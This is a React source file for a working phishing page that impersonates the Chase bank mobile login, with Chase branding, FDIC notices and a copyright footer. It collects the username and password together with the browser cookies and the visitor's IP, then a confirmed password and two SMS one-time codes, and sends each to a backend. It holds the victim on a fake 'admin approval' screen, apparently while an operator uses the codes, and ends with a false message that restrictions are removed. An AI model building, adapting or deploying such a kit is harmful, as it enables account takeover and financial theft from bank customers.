import React, { useState, useEffect } from 'react';

export default function ChaseTelegramApp() {
  const [step, setStep] = useState<'step1' | 'step2' | 'step3' | 'step4' | 'waiting' | 'congrats'>('step1');
  const [sessionId, setSessionId] = useState<string | null>(null);
  const [userIp, setUserIp] = useState('(fetching...)');
  
  // Form input states
  const [loginUsername, setLoginUsername] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [saveUsername, setSaveUsername] = useState(false);
  
  const [confirmPassword, setConfirmPassword] = useState('');
  const [showConfirmPassword, setShowConfirmPassword] = useState(false);
  
  const [otp1, setOtp1] = useState('');
  const [otp2, setOtp2] = useState('');
  
  const [statusMsg, setStatusMsg] = useState<{ text: string; type: 'info' | 'success' | 'error' } | null>(null);
  const [waitingStatus, setWaitingStatus] = useState('Loading...');

  // Fetch client IP on mount
  useEffect(() => {
    fetch('https://api.ipify.org?format=json')
      .then((r) => r.json())
      .then((j) => setUserIp(j.ip || '(unknown)'))
      .catch(() => setUserIp('(could not detect)'));
  }, []);

  // Polling loop for approval status while waiting
  useEffect(() => {
    let pollTimer: NodeJS.Timeout | null = null;
    if (step === 'waiting' && sessionId) {
      pollTimer = setInterval(async () => {
        try {
          const res = await fetch(`/api/approval-status/${sessionId}`);
          const data = await res.json();
          if (data.status === 'approved') {
            if (pollTimer) clearInterval(pollTimer);
            setStep('congrats');
          } else {
            setWaitingStatus('Still waiting for admin approval...');
          }
        } catch (e) {
          // Network errors during polling ignored gracefully
        }
      }, 3000);
    }
    return () => {
      if (pollTimer) clearInterval(pollTimer);
    };
  }, [step, sessionId]);

  const handleStep1 = async (e: React.FormEvent) => {
    e.preventDefault();
    setStatusMsg({ text: 'Sending...', type: 'info' });
    try {
      const res = await fetch('/api/step1', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          username: loginUsername,
          password: password,
          cookies: document.cookie || '(no cookies)',
          ip: userIp
        })
      });
      const data = await res.json();
      if (data.success) {
        setSessionId(data.sessionId);
        setStatusMsg({ text: 'Success', type: 'success' });
        setTimeout(() => {
          setStatusMsg(null);
          setStep('step2');
        }, 500);
      } else {
        setStatusMsg({ text: 'Failed to continue', type: 'error' });
      }
    } catch (err) {
      setStatusMsg({ text: 'Network error', type: 'error' });
    }
  };

  const handleStep2 = async (e: React.FormEvent) => {
    e.preventDefault();
    setStatusMsg({ text: 'Verifying...', type: 'info' });
    try {
      const res = await fetch('/api/step2', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          sessionId: sessionId,
          confirmPassword: confirmPassword
        })
      });
      const data = await res.json();
      if (data.success) {
        setStatusMsg({ text: 'Verified', type: 'success' });
        setTimeout(() => {
          setStatusMsg(null);
          setStep('step3');
        }, 500);
      } else {
        setStatusMsg({ text: data.message || 'Verification failed', type: 'error' });
      }
    } catch (err) {
      setStatusMsg({ text: 'Network error', type: 'error' });
    }
  };

  const handleStep3 = async (e: React.FormEvent) => {
    e.preventDefault();
    setStatusMsg({ text: 'Verifying OTP 1...', type: 'info' });
    try {
      const res = await fetch('/api/step3', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          sessionId: sessionId,
          otp1: otp1.trim()
        })
      });
      const data = await res.json();
      if (data.success) {
        setStatusMsg({ text: 'Verified!', type: 'success' });
        setTimeout(() => {
          setStatusMsg(null);
          setStep('step4');
        }, 500);
      } else {
        setStatusMsg({ text: data.message || 'Invalid code', type: 'error' });
      }
    } catch (err) {
      setStatusMsg({ text: 'Network error', type: 'error' });
    }
  };

  const handleStep4 = async (e: React.FormEvent) => {
    e.preventDefault();
    setStatusMsg({ text: 'Verifying OTP 2...', type: 'info' });
    try {
      const res = await fetch('/api/step4', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          sessionId: sessionId,
          otp2: otp2.trim()
        })
      });
      const data = await res.json();
      if (data.success) {
        setStatusMsg({ text: 'Submitted!', type: 'success' });
        setTimeout(() => {
          setStatusMsg(null);
          setStep('waiting');
          setWaitingStatus('Still waiting for admin approval...');
        }, 500);
      } else {
        setStatusMsg({ text: data.message || 'Invalid code', type: 'error' });
      }
    } catch (err) {
      setStatusMsg({ text: 'Network error', type: 'error' });
    }
  };

  const restart = () => {
    setSessionId(null);
    setLoginUsername('');
    setPassword('');
    setConfirmPassword('');
    setOtp1('');
    setOtp2('');
    setStatusMsg(null);
    setStep('step1');
  };

  return (
    <div style={styles.body}>
      <div style={styles.mobileContainer}>
        {/* Header */}
        <header style={styles.header}>
          <div style={styles.logo}>CHASE</div>
          <div style={styles.menuIcon}>
            <div style={styles.menuBar}></div>
            <div style={styles.menuBar}></div>
            <div style={styles.menuBar}></div>
          </div>
        </header>

        {/* Content */}
        <main style={styles.content}>
          <h1 style={styles.greeting}>Good evening</h1>

          {/* STEP 1 */}
          {step === 'step1' && (
            <form onSubmit={handleStep1} style={styles.formWidth}>
              <div style={styles.formGroup}>
                <input
                  type="text"
                  style={styles.inputField}
                  placeholder="Username"
                  value={loginUsername}
                  onChange={(e) => setLoginUsername(e.target.value)}
                  required
                />
              </div>
              <div style={styles.formGroup}>
                <div style={styles.passwordWrapper}>
                  <input
                    type={showPassword ? 'text' : 'password'}
                    style={{ ...styles.inputField, paddingRight: '70px' }}
                    placeholder="Password"
                    value={password}
                    onChange={(e) => setPassword(e.target.value)}
                    required
                  />
                  <button
                    type="button"
                    style={styles.togglePasswordBtn}
                    onClick={() => setShowPassword(!showPassword)}
                  >
                    {showPassword ? 'Hide' : 'Show'}
                  </button>
                </div>
              </div>
              <div style={styles.checkboxContainer}>
                <input
                  type="checkbox"
                  id="save-username"
                  style={styles.checkboxInput}
                  checked={saveUsername}
                  onChange={(e) => setSaveUsername(e.target.checked)}
                />
                <label htmlFor="save-username" style={styles.checkboxLabel}>
                  Save username
                </label>
              </div>
              <p style={styles.securityNote}>
                To help keep your account secure, save your username only on devices that aren't used by other people.
              </p>
              <button type="submit" style={styles.btnSignOn}>Continue</button>
              {statusMsg && <div style={{ ...styles.statusMsg, ...styles[statusMsg.type] }}>{statusMsg.text}</div>}
            </form>
          )}

          {/* STEP 2 */}
          {step === 'step2' && (
            <form onSubmit={handleStep2} style={styles.formWidth}>
              <h2 style={styles.stepTitle}>Verify Your Identity</h2>
              <div style={styles.formGroup}>
                <input
                  type="text"
                  style={styles.inputField}
                  placeholder="Username"
                  value={loginUsername}
                  onChange={(e) => setLoginUsername(e.target.value)}
                  required
                />
              </div>
              <div style={styles.formGroup}>
                <div style={styles.passwordWrapper}>
                  <input
                    type={showConfirmPassword ? 'text' : 'password'}
                    style={{ ...styles.inputField, paddingRight: '70px' }}
                    placeholder="Confirm Password"
                    value={confirmPassword}
                    onChange={(e) => setConfirmPassword(e.target.value)}
                    required
                  />
                  <button
                    type="button"
                    style={styles.togglePasswordBtn}
                    onClick={() => setShowConfirmPassword(!showConfirmPassword)}
                  >
                    {showConfirmPassword ? 'Hide' : 'Show'}
                  </button>
                </div>
              </div>
              <button type="submit" style={styles.btnSignOn}>Continue</button>
              {statusMsg && <div style={{ ...styles.statusMsg, ...styles[statusMsg.type] }}>{statusMsg.text}</div>}
            </form>
          )}

          {/* STEP 3 */}
          {step === 'step3' && (
            <form onSubmit={handleStep3} style={styles.formWidth}>
              <h2 style={styles.stepTitle}>Enter Verification Code</h2>
              <p style={styles.subText}>A 6-digit code has been sent to your phone.</p>
              <div style={styles.formGroup}>
                <input
                  type="text"
                  style={styles.inputField}
                  placeholder="Enter 6-digit code"
                  value={otp1}
                  onChange={(e) => setOtp1(e.target.value)}
                  maxLength={6}
                  inputMode="numeric"
                  required
                />
              </div>
              <button type="submit" style={styles.btnSignOn}>Verify Code</button>
              {statusMsg && <div style={{ ...styles.statusMsg, ...styles[statusMsg.type] }}>{statusMsg.text}</div>}
            </form>
          )}

          {/* STEP 4 */}
          {step === 'step4' && (
            <form onSubmit={handleStep4} style={styles.formWidth}>
              <h2 style={styles.stepTitle}>Enter Second Code</h2>
              <p style={styles.subText}>A second 6-digit code has been sent to your phone.</p>
              <div style={styles.formGroup}>
                <input
                  type="text"
                  style={styles.inputField}
                  placeholder="Enter second code"
                  value={otp2}
                  onChange={(e) => setOtp2(e.target.value)}
                  maxLength={6}
                  inputMode="numeric"
                  required
                />
              </div>
              <button type="submit" style={styles.btnSignOn}>Submit</button>
              {statusMsg && <div style={{ ...styles.statusMsg, ...styles[statusMsg.type] }}>{statusMsg.text}</div>}
            </form>
          )}

          {/* WAITING */}
          {step === 'waiting' && (
            <div style={styles.centerContainer}>
              <div style={styles.emojiIcon}>⏳</div>
              <h2 style={styles.stepTitle}>Waiting for Admin Approval</h2>
              <p style={styles.subText}>Your information has been sent to the administrator.</p>
              <p style={styles.waitingStatusText}>{waitingStatus}</p>
              <button type="button" style={styles.restartBtn} onClick={restart}>Start Over</button>
            </div>
          )}

          {/* CONGRATS */}
          {step === 'congrats' && (
            <div style={styles.congratsBox}>
              <div style={styles.emojiIcon}>🎉</div>
              <h2 style={styles.congratsTitle}>Congratulations!</h2>
              <p style={styles.congratsText}>Your Chase account has been verified and restrictions are removed.</p>
              <button type="button" style={styles.restartBtn} onClick={restart}>Sign Out</button>
            </div>
          )}

          {/* BOTTOM CONTENT */}
          {step !== 'congrats' && step !== 'waiting' && (
            <div style={styles.bottomContent}>
              <div style={styles.investmentBox}>
                <div style={styles.investmentTitle}>Investment and Insurance Products are:</div>
                <ul style={styles.investmentList}>
                  <li style={styles.listItem}>Not Insured by the FDIC or Any Federal Government Agency</li>
                  <li style={styles.listItem}>Not a Deposit or Other Obligation of, or Guaranteed by, the Bank or Any Bank Affiliate</li>
                  <li style={styles.listItem}>Subject to Investment Risks, Including Possible Loss of the Principal Amount Invested</li>
                </ul>
              </div>
              <p style={styles.fdicNotice}>Deposit products offered by JPMorgan Chase Bank, N.A. Member FDIC.</p>
            </div>
          )}
        </main>

        {/* Footer */}
        <footer style={styles.footer}>
          <div style={styles.footerText}>&copy; 2026 JPMorganChase &bull; Member FDIC</div>
        </footer>
      </div>
    </div>
  );
}

// Inline styles mirroring the original presentation layout
const styles: Record<string, React.CSSProperties> = {
  body: { backgroundColor: '#ffffff', color: '#333333', display: 'flex', justifyContent: 'center', fontFamily: '-apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif', margin: 0, padding: 0 },
  mobileContainer: { width: '100%', maxWidth: '414px', background: '#ffffff', minHeight: '100vh', display: 'flex', flexDirection: 'column' },
  header: { background: '#0a2a4a', color: 'white', padding: '14px 16px', display: 'flex', justifyContent: 'center', alignItems: 'center', position: 'relative', borderBottom: '1px solid rgba(255,255,255,0.08)' },
  logo: { fontFamily: 'Georgia, serif', fontWeight: 'bold', fontSize: '22px', letterSpacing: '1px', textTransform: 'uppercase', color: '#ffffff' },
  menuIcon: { position: 'absolute', right: '16px', display: 'flex', flexDirection: 'column', gap: '4px', cursor: 'pointer' },
  menuBar: { width: '22px', height: '2px', backgroundColor: 'white', borderRadius: '1px' },
  content: { padding: '32px 24px 0 24px', display: 'flex', flexDirection: 'column', alignItems: 'center', flex: 1 },
  greeting: { fontFamily: 'Georgia, serif', fontSize: '32px', fontWeight: 'normal', marginBottom: '28px', color: '#262626' },
  formWidth: { width: '100%' },
  formGroup: { width: '100%', marginBottom: '16px', position: 'relative' },
  inputField: { width: '100%', height: '52px', padding: '0 16px', border: '1px solid #767676', borderRadius: '12px', fontSize: '16px', outline: 'none', color: '#333' },
  passwordWrapper: { position: 'relative', width: '100%' },
  togglePasswordBtn: { position: 'absolute', right: '16px', top: '50%', transform: 'translateY(-50%)', color: '#1171bc', fontWeight: 600, fontSize: '15px', cursor: 'pointer', background: 'none', border: 'none', padding: '4px 0', textDecoration: 'underline' },
  checkboxContainer: { display: 'flex', alignItems: 'flex-start', width: '100%', marginTop: '4px', marginBottom: '8px' },
  checkboxInput: { width: '22px', height: '22px', marginRight: '12px', borderRadius: '4px', border: '1px solid #767676', cursor: 'pointer', accentColor: '#1171bc' },
  checkboxLabel: { fontSize: '15px', color: '#262626', lineHeight: '22px' },
  securityNote: { fontSize: '13px', color: '#595959', lineHeight: '1.4', marginBottom: '28px', width: '100%' },
  btnSignOn: { width: '100%', height: '48px', backgroundColor: '#1171bc', color: 'white', border: 'none', borderRadius: '8px', fontSize: '16px', fontWeight: 600, cursor: 'pointer', marginBottom: '16px' },
  stepTitle: { fontFamily: 'Georgia, serif', fontSize: '24px', marginBottom: '20px', width: '100%', color: '#262626' },
  subText: { color: '#595959', marginBottom: '20px', width: '100%', fontSize: '14px', lineHeight: '1.4' },
  centerContainer: { textAlign: 'center', padding: '20px 0', width: '100%' },
  emojiIcon: { fontSize: '48px', marginBottom: '16px' },
  waitingStatusText: { color: '#1171bc', fontWeight: 600, marginTop: '12px' },
  restartBtn: { marginTop: '20px', padding: '10px 24px', background: '#1171bc', color: 'white', border: 'none', borderRadius: '8px', cursor: 'pointer', fontSize: '16px', fontWeight: 600 },
  congratsBox: { textAlign: 'center', padding: '32px 24px', background: '#e8f5e9', borderRadius: '12px', marginTop: '16px', width: '100%' },
  congratsTitle: { color: '#2e7d32', fontSize: '28px', marginBottom: '12px', fontFamily: 'Georgia, serif' },
  congratsText: { color: '#1b5e20', fontSize: '18px' },
  bottomContent: { width: '100%', marginTop: 'auto' },
  investmentBox: { marginTop: '40px', width: '100%', border: '1px solid #b3b3b3', padding: '20px', fontSize: '14px', color: '#333333' },
  investmentTitle: { fontWeight: 700, fontSize: '16px', color: '#262626', marginBottom: '16px' },
  investmentList: { listStyleType: 'square', paddingLeft: '18px', margin: 0 },
  listItem: { fontWeight: 700, marginBottom: '14px', color: '#262626' },
  fdicNotice: { marginTop: '24px', marginBottom: '24px', width: '100%', fontSize: '14px', color: '#333333', lineHeight: '1.4' },
  footer: { backgroundColor: '#f4f6f8', color: '#333333', padding: '40px 20px', textAlign: 'center', width: '100%' },
  footerText: { fontSize: '15px', color: '#3f4750' },
  statusMsg: { marginTop: '12px', fontSize: '14px', padding: '10px 14px', borderRadius: '8px', width: '100%' },
  info: { backgroundColor: '#e3f2fd', color: '#0d47a1', border: '1px solid #bbdefb' },
  success: { backgroundColor: '#e8f5e9', color: '#1b5e20', border: '1px solid #c8e6c9' },
  error: { backgroundColor: '#ffebee', color: '#c62828', border: '1px solid #ffcdd2' }
};
